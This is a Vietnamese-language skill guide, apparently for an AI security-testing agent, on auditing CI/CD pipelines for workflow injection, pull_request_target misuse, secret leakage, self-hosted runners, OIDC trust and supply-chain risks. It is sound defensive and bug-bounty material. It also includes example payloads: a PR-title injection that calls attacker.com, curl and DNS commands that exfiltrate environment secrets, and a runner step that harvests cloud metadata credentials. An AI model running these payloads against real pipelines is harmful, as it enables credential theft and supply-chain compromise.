---
name: cicd-security
description: "Kiểm tra pipeline CI/CD: dữ liệu issue/PR đi vào lệnh shell, pull_request_target chạy mã ngoài, lộ bí mật, runner tự vận hành, OIDC và chuỗi cung ứng. Hướng dẫn dùng sisakulint, đọc workflow, xác minh đường đi đến tác động và ghi báo cáo. Áp dụng cho GitHub Actions, GitLab CI, CircleCI hoặc Jenkins thuộc phạm vi được phép."
---

# Kiểm tra bảo mật pipeline CI/CD

Pipeline tự động thường có quyền xây dựng, phát hành và truy cập bí mật. Một trường dữ liệu không đáng tin cậy được ghép vào lệnh có thể khiến mã chạy với quyền của hệ thống build. Cần xem cả nguồn dữ liệu, cách thực thi và quyền thực tế của job.

## 0. Kiểm tra nhanh trước khi đi sâu

Chạy cicd_scanner.sh; xem dữ liệu github.event có vào run không; kiểm tra pull_request_target kết hợp checkout PR; tìm secrets trong log; runner tự vận hành; quyền GITHUB_TOKEN; OIDC; action chưa cố định SHA; artifact được chạy sau tải; và tên package nội bộ. Mỗi dấu hiệu phải được nối với đường thực thi thật trước khi kết luận.

## 1. Công cụ cicd_scanner.sh

```bash
# Chạy trên một repo.
bash poirot/tools/cicd_scanner.sh owner/repo

# Theo tổ chức, tối đa 30 repo trong ví dụ.
bash poirot/tools/cicd_scanner.sh "org:orgname" --limit 50 --parallel 5

# Phân tích cả reusable workflow được gọi đệ quy.
bash poirot/tools/cicd_scanner.sh owner/repo --recursive --depth 5

# Chọn thư mục đầu ra.
bash poirot/tools/cicd_scanner.sh owner/repo --output-dir ./findings/target/cicd
```

Kết quả nằm tại `findings/<target>/cicd/scan_results.txt` và `summary.txt`. sisakulint tìm dữ liệu chưa tin cậy đi vào script, action dùng tag thay SHA, cách dùng pull_request_target, mẫu eval/curl-pipe-bash và tên secret xuất hiện trong run.

## 2. Dữ liệu workflow bị chèn thành mã shell

GitHub cung cấp tiêu đề/nội dung PR và issue qua context. Nếu chèn thẳng vào run, phần dữ liệu có thể thành mã lệnh. So sánh mẫu lỗi với mẫu dùng biến môi trường:

```yaml
# Mẫu nguy hiểm: pr.title do người gửi PR kiểm soát.
- name: Print PR title
  run: echo "Title: ${{ github.event.pull_request.title }}"
  # Tiêu đề PR chứa shell là payload kiểm thử; không thực thi nó ngoài môi trường được phép.
```

```yaml
# Truyền title bằng env rồi quote đúng, không ghép expression trực tiếp vào run.
- name: Print PR title
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $PR_TITLE"
```

Các context cần đối chiếu và payload minh họa gốc:

```
github.event.pull_request.title
github.event.pull_request.body
github.event.pull_request.head.ref        ← tên nhánh
github.event.issue.title
github.event.issue.body
github.event.comment.body
github.event.review.body
github.event.review_comment.body
github.event.discussion.title
github.event.discussion.body
github.head_ref                            ← tên gọi tắt tham chiếu tới tên nhánh
github.event.inputs.*                      ← đầu vào của workflow_dispatch
```

```
# Payload thử cho tiêu đề PR/issue:
"; wget -q -O- attacker.com/$(cat /etc/hostname | base64) #
```

```bash
# Tìm expression không đáng tin trong .github/workflows/.
grep -rn '\${{.*github\.event\.\(pull_request\|issue\|comment\|review\|discussion\)' .github/workflows/
grep -rn '\${{.*github\.head_ref' .github/workflows/
grep -rn '\${{.*github\.event\.inputs' .github/workflows/
```

Mục tiêu là chứng minh dữ liệu do người gửi PR/issue kiểm soát đi tới shell; không coi kết quả tìm chuỗi đơn thuần là đã thực thi.

## 3. pull_request_target chạy nhầm mã của PR

Sự kiện này chạy trong ngữ cảnh repo gốc, có thể có bí mật, nhưng workflow có thể checkout rồi thực thi mã từ nhánh PR. Khi ba điều kiện cùng có — quyền của repo gốc, mã PR ngoài và bước chạy mã — mới hình thành đường tác động được mô tả.

```yaml
on: pull_request_target

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
        with:
          ref: ${{ github.event.pull_request.head.sha }}  # Mã từ PR không đáng tin.
      - run: npm test  # Thực thi script package.json do PR kiểm soát.
```

```bash
grep -rn 'pull_request_target' .github/workflows/
# Đối chiếu cùng job có checkout PR head không.
grep -A 20 'pull_request_target' .github/workflows/*.yml | grep -E '(head\.sha|head_ref|checkout)'
```

## 4. Bí mật trong log và quyền GITHUB_TOKEN

Kiểm tra log có in bí mật hoặc chuyển chúng ra ngoài; đồng thời xem token tự tạo được phép đẩy mã, tạo release, đọc repo riêng hay phê duyệt PR hay không. Các khả năng này phụ thuộc quyền thực tế được gán.

```bash
# Tìm secret bị in qua khối run.
grep -rn 'echo.*secrets\.' .github/workflows/
grep -rn 'cat.*secrets\.' .github/workflows/
grep -rn 'env.*secrets\.' .github/workflows/ | grep -v '^#'
```

```yaml
# Kiểm quyền workflow có rộng hơn cần thiết không.
permissions:
  contents: write    # Quyền có thể push hoặc xóa mã nguồn.
  packages: write    # Quyền có thể phát hành package ngoài dự kiến.
  pull-requests: write
```

Ví dụ PoC trong nguồn minh họa truyền dữ liệu bằng HTTP/DNS:

```bash
# Trong khối run bị ảnh hưởng bởi injection.
curl "https://attacker.com/?d=$(printenv | base64 -w0)"
# Hoặc đối chiếu tương tác DNS qua kênh thử được kiểm soát.
nslookup "$(printenv SECRET | md5sum | cut -c1-20).attacker.com"
```

## 5. Runner tự vận hành trong repo công khai

Job từ fork/PR có thể chạy trên máy thuộc hạ tầng tổ chức nếu workflow cho phép. Chuỗi cần xác minh là fork → PR thay workflow → job chạy trên runner nội bộ → quyền mạng/metadata/bí mật của runner.

```bash
# Trong các file workflow.
grep -rn 'self-hosted' .github/workflows/
# Kết hợp với điều kiện repo có nhận PR từ fork không.
# Tìm trigger có thể chạy trên runner tự quản.
grep -B5 'self-hosted' .github/workflows/*.yml | grep -E '(pull_request|push)'
```

```yaml
# Phần thay đổi được thêm vào fork thử nghiệm:
jobs:
  pwn:
    runs-on: self-hosted
    steps:
      - name: Recon
        run: |
          curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ \
            | xargs -I{} curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/{}
```

Phải kiểm tra chương trình có cho phép mở PR và kích hoạt workflow đó trước khi áp dụng PoC.

## 6. OIDC và quyền đám mây

OIDC giúp workflow lấy thông tin xác thực ngắn hạn. Policy tin cậy quá rộng có thể cho nhánh hoặc repo không dự kiến nhận role AWS/GCP/Azure.

```bash
# Tìm cách dùng OIDC và giới hạn trust policy.
grep -rn 'id-token.*write\|configure-aws-credentials\|google-github-actions\|azure/login' .github/workflows/
```

```json
{
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
      "token.actions.githubusercontent.com:sub": "repo:org/*:*"
    }
  }
}
```

Xác định role đích, policy có giới hạn đúng repo/nhánh như ref:refs/heads/main không, các claim được kiểm tra thế nào và role đó làm được gì. Ví dụ policy gốc cho phép mọi nhánh trong tổ chức assume role là dấu hiệu cần xem kỹ.

## 7. Action và package thuộc chuỗi cung ứng

Action dùng @main/@v1 thay commit SHA có thể thay đổi khi nguồn thay đổi. Với dependency confusion, kiểm tra package nội bộ có khả năng bị lấy nhầm từ registry công khai ở phiên bản cao hơn không; phải chứng minh đúng luồng resolver/build, không chỉ thấy tên chưa đăng ký.

```yaml
# Tham chiếu có thể đổi nếu tài khoản maintainer bị chiếm; xem ràng buộc chuỗi cung ứng.
uses: actions/checkout@v3

# Cố định commit SHA cụ thể trong ví dụ.
uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
```

```bash
# Tìm tên package nội bộ trong cấu hình.
grep -rn '"registry"' package.json .npmrc
grep -rn 'index-url\|extra-index-url' requirements.txt pip.conf setup.py
# Đối chiếu tên đó trên registry public, không đăng ký/đẩy package khi chưa được phép.
```

## 8. Các nhóm lỗi và mức theo ví dụ gốc

| Nhóm | Điều kiện kích hoạt | Mức | CVSS gốc |
|---|---|---|---|
| Chèn qua tiêu đề PR | Context đi vào run. | Critical | 9.0–10.0 |
| pull_request_target + checkout | Nhận PR từ fork và chạy mã nhánh đó. | Critical | 9.0–10.0 |
| Runner tự vận hành | Repo công khai dùng runs-on: self-hosted. | High | 7.5–9.0 |
| OIDC tin cậy quá rộng | Claim mọi repo/nhánh được chấp nhận. | High | 7.5–8.5 |
| Secret trong log | In secrets từ workflow. | Medium | 5.5–7.0 |
| Action chưa cố định | Dùng @main/@v1. | Low–Medium | 3.0–5.5 |
| Artifact bị thay nội dung | Tải rồi chạy mà không xác minh chữ ký. | Medium | 5.5–7.0 |
| Lạm dụng token ghi | Đẩy được vào nhánh bảo vệ. | Medium | 5.5–7.0 |
| Dependency confusion | Build lấy package nội bộ từ registry công khai. | High | 7.5–9.0 |
| workflow_dispatch injection | Input chưa kiểm tra đi vào run. | Medium–High | 6.0–8.0 |

## 9. Các chuỗi tác động

Các mẫu nguồn: IDOR ở `/api/repos/{id}/settings` → đọc cấu hình CI/CD/bí mật; stored XSS ở GitHub Enterprise → lấy token → dùng quyền token; action không cố định → mã build bị thay → bản phát hành production bị ảnh hưởng. Phải chứng minh từng mắt xích, không tự suy ra quyền từ tên công cụ.

## 10. Nội dung báo cáo

Nêu repo, tệp workflow, dòng và sự kiện nhận dữ liệu; người kiểm thử kiểm soát trường nào; đường dữ liệu vào run; quyền và bí mật của job; PoC cùng log/yêu cầu mạng chứng minh; tác động và cách sửa. Mẫu gốc tập trung workflow injection qua dữ liệu sự kiện và yêu cầu ghi lại bằng chứng thực thi.

## 11. Lưu ý phạm vi

Nhiều chương trình chỉ cho repo công khai; xác nhận trước khi xem repo riêng. Runner tự vận hành thường đòi mở PR thật để job chạy; kiểm tra điều khoản cho phép. Không kích hoạt workflow có thể tác động production khi chưa có cho phép bằng văn bản. Đọc SECURITY.md và quy định CI/CD riêng của chương trình.

## 12. Công cụ tham khảo

bash poirot/tools/external_arsenal.sh  # Xem công cụ có sẵn; cài công cụ còn thiếu theo môi trường.

```bash
# Đọc log workflow public mà API cho truy cập, không suy ra mọi log đều không cần auth.
gh run list --repo owner/repo --limit 10
gh run view <run-id> --log --repo owner/repo

# Liệt kê tên secret được phép xem; API không trả giá trị của chúng.
gh secret list --repo owner/repo
```

Lệnh liệt kê secret chỉ cho thấy tên, không trả giá trị bí mật qua API như ghi chú của nguồn.
